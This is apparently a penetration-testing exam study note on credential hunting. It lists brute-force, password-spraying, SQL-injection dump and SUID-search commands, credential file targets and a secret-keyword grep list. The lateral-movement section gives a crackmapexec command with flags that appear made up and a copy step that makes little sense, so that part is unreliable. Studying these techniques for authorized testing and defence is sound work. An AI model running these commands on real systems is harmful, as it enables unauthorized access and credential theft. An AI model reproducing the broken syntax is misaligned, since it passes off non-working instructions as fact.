```markdown
---
tags:
  - cpts
  - penetration-testing
  - credential-hunting
date: "2023-11-09"
status: complete
difficulty: intermediate
---

# Credential Hunting

> **🎯 Objective:** Identify and extract credentials from various sources during a penetration test.

---

## 📋 Overview

Credential hunting is the process of identifying, extracting, and validating credentials within a target environment. This phase focuses on finding plaintext passwords, SSH keys, database connection strings, and other sensitive information that can be used to gain unauthorized access or escalate privileges.

**Key Concepts:**
- Credential Harvesting
- Password Cracking
- Privilege Escalation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script vuln <TARGET_IP>
```

### Service-Specific Enumeration
```bash
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP>
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak Password Policies | Increased risk of brute-force attacks | High |
| Misconfigured Services | Unauthorized access to sensitive data | Medium |
| Unencrypted Credentials | Exposure of plaintext passwords | Critical |

### Misconfiguration Checklist
- [ ] Weak or default credentials on services.
- [ ] Insecure file permissions allowing read access to sensitive files.
- [ ] Missing encryption for stored credentials.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Brute Force SSH
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP>
```

### Attack Vector 2: SMB Enumeration & Password Cracking
```bash
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt
```

### Attack Vector 3: SQL Injection for DB Credentials
```bash
sqlmap --dbms=mysql -u "http://<TARGET_IP>/login.php?user=admin" --dump-all
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
find / -type f -perm -4000 -exec ls -ld {} \;
```

### Persistence & Lateral Movement
```bash
crackmapexec smb <TARGET_IP> -u user.txt -p pass.txt --shares
crackmapexec smb <TARGET_IP> -u user.txt -p pass.txt --smbencrypt=ntlmv2 --share=ADMIN$ --command='copy \\<TARGET_IP>\c$\windows\regedit.exe c:\temp'
```

---

## 🗺️ Exam Mental Model

```text
Credential Hunting -> Initial Reconnaissance -> Service-Specific Enumeration -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Credential Hunting Rule of Thumb
> Always prioritize the search for plaintext credentials and encrypted hashes.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Brute Force SSH | Use fail2ban or similar tools to block IP addresses after multiple failed login attempts. | Implement strong password policies and use multi-factor authentication (MFA). |
| SMB Enumeration & Password Cracking | Monitor for unusual SMB activity using SIEM tools. | Regularly audit service configurations and ensure encryption of stored credentials. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use automated tools like Hydra, CrackMapExec, and SQLMap to identify weak points.
> 2. Look for plaintext credentials in files, databases, and backups.
> 3. Exploit misconfigured services to gain unauthorized access.

---

## 🔗 Related Topics

- [[Password Cracking]]
- [[Privilege Escalation]]
- [[Service Enumeration]]

---

## 🧪 Practice

- [ ] HTB Room: `Candy`
- [ ] CTF Challenge: `OverTheWire Bandit Level 10`
- [ ] Reproduce exploit manually without tools
```